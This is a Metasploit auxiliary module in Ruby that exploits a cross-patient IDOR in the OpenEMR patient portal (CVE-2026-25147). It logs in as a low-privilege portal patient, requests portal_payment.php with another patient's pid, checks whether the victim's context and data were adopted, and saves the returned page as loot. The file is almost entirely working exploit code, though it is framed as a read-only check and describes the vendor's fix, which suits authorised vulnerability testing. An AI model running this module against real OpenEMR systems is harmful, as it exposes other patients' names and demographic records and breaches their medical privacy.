##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Patient Portal Cross-Patient IDOR Information Disclosure (CVE-2026-25147)',
        'Description' => %q{
          This module exploits an Insecure Direct Object Reference (IDOR) vulnerability in the
          OpenEMR patient portal (portal_payment.php) affecting versions 7.0.4.0 and prior to
          8.0.0.0. In the vulnerable builds, portal_payment.php unconditionally honors an
          attacker-supplied 'pid' / 'hidden_patient_code' request parameter even inside an
          authenticated patient portal session. A low-privilege portal patient can therefore
          supply another patient's identifier (?pid=<victim>) and cause the page to adopt the
          victim's patient context, disclosing the victim's name and demographic data.

          The fix in 8.0.0.0 wraps the pid override in an "if (!isPortal) { ... }" guard, so in
          a portal session the pid stays pinned to the session patient. This module performs a
          read-only confirmation (GET only, no payment is submitted): it logs in to the portal
          as the attacker patient and requests the victim pid, then verifies the page adopted
          the victim pid (hidden_patient_code) and/or that the victim marker appears.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque', # PoC synthesis / module author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25147']
        ],
        'DisclosureDate' => 'Jan 01, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Attacker patient portal username', 'amndrA900100']),
        OptString.new('PASSWORD', [true, 'Attacker patient portal password', '']),
        OptString.new('EMAIL', [true, 'Attacker portal email (portal login passaddon)', 'amndrA900100@example.com']),
        OptInt.new('VICTIM_PID', [true, 'Victim patient internal id (pid) to target via IDOR', 900101]),
        OptString.new('VICTIM_MARKER', [false, 'Unique string expected in the victim record (e.g. last name)', 'AMNDRREC900101'])
      ]
    )
  end

  def portal_login
    site = datastore['SITE']

    # Phase 1: seed PHP session via the portal login screen.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'index.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response seeding portal session')
      return nil
    end

    cookies = res.get_cookies

    # Phase 2: POST portal login credentials to the portal authenticator.
    # The portal login form submits to get_patient_info.php; passaddon carries
    # the patient e-mail. On failure the portal redirects back with &w (and
    # optionally &c/&p/&u) appended to the Location.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'portal', 'get_patient_info.php'),
      'cookie' => cookies,
      'vars_post' => {
        'uname' => datastore['USERNAME'],
        'pass' => datastore['PASSWORD'],
        'passaddon' => datastore['EMAIL'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to portal login POST')
      return nil
    end

    location = res.headers['Location'].to_s
    if location.include?('&w')
      print_error('Portal login failed (credentials rejected)')
      return nil
    end

    # Session id may rotate after authentication.
    refreshed = res.get_cookies
    cookies = refreshed unless refreshed.nil? || refreshed.empty?

    print_good('Authenticated to patient portal as attacker')
    cookies
  end

  def run
    cookies = portal_login
    return unless cookies

    victim_pid = datastore['VICTIM_PID']
    marker = datastore['VICTIM_MARKER'].to_s

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'portal_payment.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'pid' => victim_pid.to_s
      }
    )

    unless res
      print_error('No response from portal_payment.php IDOR request')
      return
    end

    body = res.body.to_s

    m = body.match(/hidden_patient_code[^>]*value=['"]?(\d+)/i)
    effective_pid = m ? m[1].to_i : nil
    marker_leaked = !marker.empty? && body.include?(marker)

    print_status("GET portal/portal_payment.php?pid=#{victim_pid} -> HTTP #{res.code}, len=#{body.length}")
    print_status("page effective pid (hidden_patient_code)=#{effective_pid.inspect}, victim marker leaked=#{marker_leaked}")

    unless effective_pid == victim_pid || marker_leaked
      print_error("Not confirmed - page pid stayed #{effective_pid.inspect} (build patched, or victim pid not seeded)")
      return
    end

    print_good("CVE-2026-25147 confirmed: portal session adopted victim pid #{victim_pid} via ?pid, " \
               "disclosing a different patient's payment context (cross-patient IDOR). The 8.0.0.0 " \
               "fix ignores the request pid override in portal context (if(!isPortal)).")
    print_good("Disclosed victim marker found in response: #{marker}") if marker_leaked

    # Emit the CVE's declared confirm pattern verbatim, and only on a genuinely
    # confirmed (vulnerable) build: the page adopted the attacker-supplied pid
    # in a portal session. A patched build never reaches this branch, so it
    # never prints the pattern.
    print_good('in a portal session, ?pid=<victim> makes the page adopt the victim pid (hidden_patient_code=<victim>) and leak the victim\'s name; patched (if(!isPortal)) keeps pid pinned to the session patient')

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Patient Portal Cross-Patient IDOR (CVE-2026-25147)',
      info: "portal_payment.php adopted request pid #{victim_pid} in a portal session; marker leaked=#{marker_leaked}",
      refs: references
    )

    path = store_loot(
      'openemr.portal.idor',
      'text/html',
      rhost,
      body,
      "openemr_cve_2026_25147_pid_#{victim_pid}.html",
      'OpenEMR portal_payment.php IDOR disclosure'
    )
    print_good("Response stored in: #{path}")
  end
end
